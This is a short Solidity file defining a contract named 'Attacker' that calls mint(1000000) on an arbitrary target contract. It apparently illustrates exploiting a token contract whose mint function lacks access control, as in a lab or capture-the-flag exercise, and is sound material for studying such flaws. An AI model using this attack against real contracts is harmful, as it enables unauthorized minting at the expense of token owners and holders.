// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;

interface ITarget {
    function mint(uint256 amount) external;
}

contract Attacker {

    ITarget victim;

    function attack(address target) external payable {
        victim = ITarget(target);

        victim.mint(1000000);

    }
}